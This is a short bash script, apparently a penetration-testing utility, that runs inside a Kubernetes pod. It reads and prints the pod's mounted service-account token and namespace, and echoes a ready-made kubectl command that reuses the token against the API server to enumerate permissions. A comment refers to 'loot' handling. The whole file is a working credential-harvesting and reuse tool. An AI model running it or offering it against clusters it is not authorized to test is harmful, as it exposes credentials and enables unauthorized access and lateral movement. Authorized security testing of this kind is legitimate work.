#!/usr/bin/env bash
# Run from inside a pod (or via `kubectl exec`) - pulls the mounted
# service-account token, CA cert, and namespace so they can be reused
# against the API server from outside the pod with plain curl/kubectl.
set -uo pipefail

base=/var/run/secrets/kubernetes.io/serviceaccount
if [ ! -d "$base" ]; then
  echo "No service-account volume mounted at $base - automountServiceAccountToken may be disabled here."
  exit 1
fi

echo "== namespace =="
cat "$base/namespace"
echo
echo "== token (treat as a credential - handle per loot-retention policy) =="
cat "$base/token"
echo
echo "== API server (from env) =="
echo "https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT}"
echo
echo "== reuse example =="
echo "kubectl --server=https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT} \\"
echo "  --certificate-authority=$base/ca.crt --token=\$(cat $base/token) auth can-i --list"
